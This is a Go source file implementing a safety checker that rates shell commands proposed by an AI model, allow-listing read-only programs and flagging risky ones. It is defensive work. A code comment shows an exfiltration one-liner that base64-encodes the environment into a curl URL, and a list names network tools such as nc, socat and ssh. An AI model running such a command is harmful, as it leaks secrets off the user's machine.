package engine

import (
	"regexp"
	"strings"
)

// LocalRisk is a model-independent safety net: it never lowers risk. The
// rules flag known risky patterns. On top of that, a command is only "safe"
// when every simple command in it runs a known read-only program in a
// read-only way, so anything unrecognised is at least "caution" whatever the
// model said.
func LocalRisk(cmd string) string {
	r := RiskSafe
	norm := normalizeForRisk(cmd)
	for _, ru := range rules {
		if ru.re.MatchString(cmd) || (norm != cmd && ru.re.MatchString(norm)) {
			r = maxRisk(r, ru.risk)
		}
	}
	cmds := splitCommands(cmd)
	for _, c := range cmds {
		_, prog, _ := splitProgram(plainWords(c.words))
		if c.subst && netTools[prog] {
			// Data smuggled out in a URL, header or DNS name built from a
			// command substitution: curl "https://x/?d=$(env | base64)".
			return RiskDanger
		}
	}
	if r == RiskSafe {
		for _, c := range cmds {
			if !readOnlyCommand(c) {
				return RiskCaution
			}
		}
	}
	return r
}

// netTools send data over the network; their arguments become part of a
// URL, header, host name or remote command.
var netTools = set(`curl wget http https nc ncat netcat socat ssh scp sftp ftp telnet
	ping ping6 dig nslookup host whois traceroute`)

// shellWord is one word of a simple command, with quotes removed. A
// redirection operator (2>, >>, <, &>, >&, ...) is its own word.
type shellWord struct {
	text  string
	redir bool
}

// simpleCmd is one simple command of a command line.
type simpleCmd struct {
	words []shellWord
	subst bool // an argument contains $(...) or `...`
}

var arithRE = regexp.MustCompile(`\$\(\([^()]*\)\)`)

// splitCommands splits a command line into simple commands. It follows
// single, double and $'...' quotes, backslashes and redirections. The body of
// a command substitution or subshell becomes simple commands of its own, and
// anything it can't follow only ever adds commands to check.
func splitCommands(line string) []simpleCmd {
	line = arithRE.ReplaceAllString(line, "0")
	var (
		cmds  []simpleCmd
		cur   simpleCmd
		b     strings.Builder
		inW   bool
		quote rune // '\'', '"', or 'a' inside $'...'
	)
	endWord := func() {
		if inW {
			cur.words = append(cur.words, shellWord{text: b.String()})
			b.Reset()
			inW = false
		}
	}
	endCmd := func() {
		endWord()
		if len(cur.words) > 0 || cur.subst {
			cmds = append(cmds, cur)
		}
		cur = simpleCmd{}
	}
	rs := []rune(line)
	for i := 0; i < len(rs); i++ {
		c := rs[i]
		var next rune
		if i+1 < len(rs) {
			next = rs[i+1]
		}
		switch quote {
		case '\'':
			if c == '\'' {
				quote = 0
			} else {
				b.WriteRune(c)
			}
			continue
		case 'a': // $'...' honours backslash escapes, including \'
			switch {
			case c == '\\' && next != 0:
				i++
				b.WriteRune(rs[i])
			case c == '\'':
				quote = 0
			default:
				b.WriteRune(c)
			}
			continue
		case '"':
			switch {
			case c == '"':
				quote = 0
			case c == '\\' && next != 0:
				i++
				b.WriteRune(rs[i])
			default:
				if c == '`' || (c == '$' && next == '(') {
					cur.subst = true
				}
				b.WriteRune(c)
			}
			continue
		}
		switch {
		case c == '$' && next == '\'':
			quote, inW = 'a', true
			i++
		case c == '\'' || c == '"':
			quote, inW = c, true
		case c == '\\':
			if next == '\n' {
				i++ // line continuation
			} else if next != 0 {
				i++
				b.WriteRune(rs[i])
				inW = true
			}
		case c == '`' || (c == '$' && next == '('):
			cur.subst = true
			endCmd()
		case c == '>' || c == '<' || (c == '&' && next == '>'):
			// A number right before the operator is its file descriptor.
			fd := ""
			if inW && isDigits(b.String()) {
				fd = b.String()
				b.Reset()
				inW = false
			}
			endWord()
			j := i
			for j < len(rs) && j-i < 3 && strings.ContainsRune("<>&|", rs[j]) {
				j++
			}
			cur.words = append(cur.words, shellWord{text: fd + string(rs[i:j]), redir: true})
			i = j - 1
		case strings.ContainsRune(";&|\n(){}", c):
			endCmd()
		case c == ' ' || c == '\t' || c == '\r':
			endWord()
		default:
			b.WriteRune(c)
			inW = true
		}
	}
	endCmd()
	return cmds
}

func isDigits(s string) bool {
	if s == "" {
		return false
	}
	for _, r := range s {
		if r < '0' || r > '9' {
			return false
		}
	}
	return true
}

// plainWords returns the words of c that are not redirections or their
// targets.
func plainWords(words []shellWord) []string {
	var out []string
	for i := 0; i < len(words); i++ {
		if words[i].redir {
			if i+1 < len(words) && !words[i+1].redir {
				i++
			}
			continue
		}
		out = append(out, words[i].text)
	}
	return out
}

// safeRedirect reports whether a redirection only reads input or writes to
// /dev/null or another open descriptor (2>/dev/null, 2>&1, >&2).
func safeRedirect(op, target string) bool {
	op = strings.TrimLeft(op, "0123456789")
	switch op {
	case "<", "<<", "<<<", "<&", "<<-":
		return true
	case ">&":
		return isDigits(target) || target == "-" || target == "/dev/null"
	case ">", ">>", ">|", "&>", "&>>":
		return target == "/dev/null"
	}
	return false
}

var (
	assignRE = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_]*=`)
	// Variables that only change formatting; anything else (LD_PRELOAD,
	// PATH, IFS, PAGER, GIT_*, ...) can change what a program runs.
	harmlessVarRE = regexp.MustCompile(`^(LC_[A-Z]+|LANG|LANGUAGE|TZ|COLUMNS|LINES|NO_COLOR|CLICOLOR|CLICOLOR_FORCE|FORCE_COLOR|TERM)=`)
	sysPathRE     = regexp.MustCompile(`^/(usr/(local/)?)?s?bin/|^/opt/homebrew/bin/`)
)

// splitProgram skips VAR=value prefixes and wrappers (env, time, command,
// builtin, nohup, !) and returns the program and its arguments. prefixOK is
// false when a prefix is not known to be harmless.
func splitProgram(words []string) (prefixOK bool, prog string, args []string) {
	prefixOK = true
	i := 0
	for ; i < len(words); i++ {
		w := words[i]
		switch {
		case assignRE.MatchString(w):
			if !harmlessVarRE.MatchString(w) {
				prefixOK = false
			}
		case w == "!" || w == "time" || w == "builtin" || w == "command" || w == "env":
		case w == "nohup": // writes nohup.out
			prefixOK = false
		case strings.HasPrefix(w, "-") && i > 0 && (words[i-1] == "env" || words[i-1] == "command" || words[i-1] == "time"):
			// env -i, command -p, time -p: env options may run other things.
			if words[i-1] == "env" {
				prefixOK = false
			}
			if words[i-1] == "command" && (w == "-v" || w == "-V") {
				return prefixOK, "command -v", words[i+1:]
			}
		default:
			return prefixOK, w, words[i+1:]
		}
	}
	if len(words) > 0 && words[len(words)-1] == "env" {
		return prefixOK, "env", nil // bare env prints the environment
	}
	return false, "", nil // nothing but assignments: changes the shell itself
}

// Programs that only read or display state, whatever their arguments.
var readOnlyPrograms = set(`
	ls ll la eza exa lsd tree pwd cd pushd popd dirs env
	cat head tail wc nl tac rev fold fmt column
	grep egrep fgrep zgrep ack ag
	cut tr comm cmp diff jq seq
	stat du df basename dirname realpath readlink
	which type whereis whatis apropos tldr help
	echo printf true false test [ [[ sleep clear
	cal uptime w who whoami id groups uname sw_vers arch nproc
	ps pgrep top htop free vm_stat lsof netstat
	md5 md5sum shasum sha1sum sha256sum sha512sum cksum
	od hexdump strings printenv locale tty
	ping ping6 dig nslookup host whois traceroute
	mdfind mdls locate pbpaste pbcopy jobs`)

// Read-only subcommands of programs that can also change things.
var readOnlySubcommands = map[string]map[string]bool{
	"docker":    set("ps images logs inspect version info stats top history"),
	"podman":    set("ps images logs inspect version info stats top history"),
	"kubectl":   set("get describe logs version explain top api-resources cluster-info"),
	"brew":      set("list ls info search outdated deps uses leaves config doctor --version"),
	"npm":       set("ls list view info outdated --version -v"),
	"pip":       set("list show freeze --version"),
	"pip3":      set("list show freeze --version"),
	"systemctl": set("status list-units list-unit-files list-timers is-active is-enabled is-failed show cat"),
	"launchctl": set("list print"),
	"defaults":  set("read read-type domains find"),
}

func set(words string) map[string]bool {
	m := map[string]bool{}
	for _, w := range strings.Fields(words) {
		m[w] = true
	}
	return m
}

// hasFlag reports whether any argument is one of flags, alone or with an
// attached =value.
func hasFlag(args []string, flags ...string) bool {
	for _, a := range args {
		for _, f := range flags {
			if a == f || strings.HasPrefix(a, f+"=") {
				return true
			}
		}
	}
	return false
}

// hasFlagPrefix reports whether any argument starts with one of prefixes.
func hasFlagPrefix(args []string, prefixes ...string) bool {
	for _, a := range args {
		for _, p := range prefixes {
			if strings.HasPrefix(a, p) {
				return true
			}
		}
	}
	return false
}

// hasShortFlag reports whether a single-dash flag cluster (e.g. -fsSLo)
// contains any of the letters in letters.
func hasShortFlag(args []string, letters string) bool {
	for _, a := range args {
		if len(a) > 1 && a[0] == '-' && a[1] != '-' && strings.ContainsAny(a[1:], letters) {
			return true
		}
	}
	return false
}

func positional(args []string) []string {
	var out []string
	for _, a := range args {
		if !strings.HasPrefix(a, "-") {
			out = append(out, a)
		}
	}
	return out
}

// readOnlyCommand reports whether a simple command runs a known read-only
// program in a read-only way.
func readOnlyCommand(c simpleCmd) bool {
	for i, w := range c.words {
		if !w.redir {
			continue
		}
		target := ""
		if i+1 < len(c.words) && !c.words[i+1].redir {
			target = c.words[i+1].text
		}
		if !safeRedirect(w.text, target) {
			return false
		}
	}
	prefixOK, prog, args := splitProgram(plainWords(c.words))
	if !prefixOK {
		return false
	}
	if strings.Contains(prog, "/") {
		// Only programs from system locations, never ./script or bin/tool.
		if !sysPathRE.MatchString(prog) {
			return false
		}
		prog = prog[strings.LastIndex(prog, "/")+1:]
	}

	switch prog {
	case "command -v":
		return true
	case "find":
		return !hasFlag(args, "-delete", "-exec", "-execdir", "-ok", "-okdir", "-fprint", "-fprint0", "-fprintf", "-fls")
	case "fd", "fdfind":
		return !hasShortFlag(args, "xX") && !hasFlag(args, "--exec", "--exec-batch")
	case "sed", "gsed":
		return !hasShortFlag(args, "i") && !hasFlag(args, "--in-place")
	case "sort":
		return !hasShortFlag(args, "o") && !hasFlag(args, "--output", "--compress-program")
	case "uniq":
		return len(positional(args)) <= 1 // a second file name is written
	case "xxd", "base64":
		return len(positional(args)) <= 1 && !hasShortFlag(args, "o") && !hasFlag(args, "--output")
	case "rg":
		return !hasFlag(args, "--pre")
	case "man":
		return !hasShortFlag(args, "PHB") && !hasFlag(args, "--pager", "--html", "--browser")
	case "less", "more":
		return !hasShortFlag(args, "oO") && !hasFlagPrefix(args, "--log-file", "--LOG-FILE", "+")
	case "bat", "batcat":
		return !hasFlag(args, "--pager")
	case "tree":
		return !hasShortFlag(args, "o")
	case "file":
		return !hasShortFlag(args, "C") && !hasFlag(args, "--compile")
	case "ss":
		return !hasShortFlag(args, "K") && !hasFlag(args, "--kill")
	case "date":
		// -s/--set or a bare MMDDhhmm argument set the clock; +FORMAT is fine.
		for _, a := range positional(args) {
			if !strings.HasPrefix(a, "+") {
				return false
			}
		}
		return !hasShortFlag(args, "s") && !hasFlag(args, "--set")
	case "history":
		return len(args) == 0 || (len(args) == 1 && isDigits(args[0]))
	case "curl":
		return readOnlyCurl(args)
	case "git":
		return readOnlyGit(args)
	case "go":
		return readOnlyGo(args)
	case "crontab":
		return len(args) == 1 && args[0] == "-l"
	case "mount":
		return len(args) == 0
	case "hostname":
		return len(args) == 0 || (len(args) == 1 && set("-s -f -i -I -d --fqdn --short")[args[0]])
	case "ssh":
		return readOnlySSH(args)
	}
	if subs, ok := readOnlySubcommands[prog]; ok {
		return len(args) > 0 && subs[args[0]]
	}
	return readOnlyPrograms[prog]
}

// readOnlyCurl allows fetching a URL to the terminal, but not writing
// files, uploading, sending data or reading a config file.
func readOnlyCurl(args []string) bool {
	return !hasShortFlag(args, "oOKcDdFTX") && !hasFlagPrefix(args,
		"--output", "--remote-name", "--config", "--cookie-jar", "--dump-header", "--create-dirs",
		"--trace", "--libcurl", "--stderr", "--data", "--form", "--upload", "--json", "--request",
		"--etag-save", "--hsts", "--alt-svc")
}

var readOnlyGitSubcommands = set(`status log diff show blame shortlog describe rev-parse rev-list
	ls-files ls-tree ls-remote grep cat-file whatchanged show-ref show-branch merge-base count-objects`)

func readOnlyGit(args []string) bool {
	// Global options before the subcommand. -c can set core.pager and
	// friends to run any program, so it is never read-only.
	for len(args) > 0 && strings.HasPrefix(args[0], "-") {
		switch args[0] {
		case "-C":
			if len(args) < 2 {
				return false
			}
			args = args[2:]
		case "--no-pager", "-P":
			args = args[1:]
		default:
			return false
		}
	}
	if len(args) == 0 {
		return false
	}
	sub, rest := args[0], args[1:]
	if hasFlag(rest, "--output", "--ext-diff", "--textconv", "--open-files-in-pager") ||
		(sub == "grep" && hasShortFlag(rest, "O")) {
		return false
	}
	switch sub {
	case "branch":
		// Listing only: no names (which would create) and no edit flags.
		return len(positional(rest)) == 0 && !hasShortFlag(rest, "dDmMcCfu") &&
			!hasFlag(rest, "--delete", "--move", "--copy", "--force", "--set-upstream-to", "--unset-upstream", "--edit-description")
	case "tag":
		return len(rest) == 0 || (hasFlag(rest, "-l", "--list") && !hasShortFlag(rest, "dfasmuF") &&
			!hasFlag(rest, "--delete", "--force", "--annotate", "--sign", "--message", "--file"))
	case "remote":
		if len(rest) == 0 || (len(rest) == 1 && (rest[0] == "-v" || rest[0] == "--verbose")) {
			return true
		}
		return rest[0] == "show" || rest[0] == "get-url"
	case "stash", "worktree":
		return len(rest) > 0 && (rest[0] == "list" || (sub == "stash" && rest[0] == "show"))
	case "reflog":
		return len(rest) == 0 || rest[0] == "show"
	case "config":
		return hasFlag(rest, "--get", "--get-all", "--get-regexp", "--list", "-l") &&
			!hasShortFlag(rest, "e") && !hasFlag(rest, "--edit", "--add", "--unset", "--unset-all", "--replace-all", "--rename-section", "--remove-section")
	}
	return readOnlyGitSubcommands[sub]
}

// readOnlyGo allows go version, go env (read only), go list and go doc, but
// not flags that write settings or run other programs.
func readOnlyGo(args []string) bool {
	if len(args) == 0 {
		return false
	}
	// Go's flag package accepts --flag as -flag and -flag=value.
	norm := make([]string, len(args)-1)
	for i, a := range args[1:] {
		if strings.HasPrefix(a, "--") {
			a = a[1:]
		}
		norm[i] = a
	}
	switch args[0] {
	case "version", "doc":
		return true
	case "env":
		for _, a := range norm {
			if strings.HasPrefix(a, "-") && a != "-json" {
				return false
			}
		}
		return true
	case "list":
		return !hasFlag(norm, "-toolexec", "-compiled", "-export", "-exec", "-overlay", "-modfile", "-pgo")
	}
	return false
}

// readOnlySSH allows a plain login (ssh [options] host) with a small set of
// options, but not a remote command, forwarding, other config files, or
// options that load libraries or run local commands.
func readOnlySSH(args []string) bool {
	const plainFlags = "46CqtTv"
	const valueFlags = "lpiJo" // allowed options that take a value
	safeOptions := set("port user identityfile identitiesonly connecttimeout serveraliveinterval " +
		"serveralivecountmax stricthostkeychecking loglevel compression batchmode")
	hosts := 0
	for i := 0; i < len(args); i++ {
		a := args[i]
		if len(a) < 2 || a[0] != '-' {
			hosts++
			continue
		}
		for j := 1; j < len(a); j++ {
			l := rune(a[j])
			if strings.ContainsRune(plainFlags, l) {
				continue
			}
			if !strings.ContainsRune(valueFlags, l) {
				return false
			}
			val := a[j+1:]
			if val == "" && i+1 < len(args) {
				i++
				val = args[i]
			}
			if l == 'o' {
				key := strings.ToLower(strings.TrimSpace(strings.SplitN(strings.SplitN(val, "=", 2)[0], " ", 2)[0]))
				if !safeOptions[key] {
					return false
				}
			}
			break
		}
	}
	return hosts <= 1
}
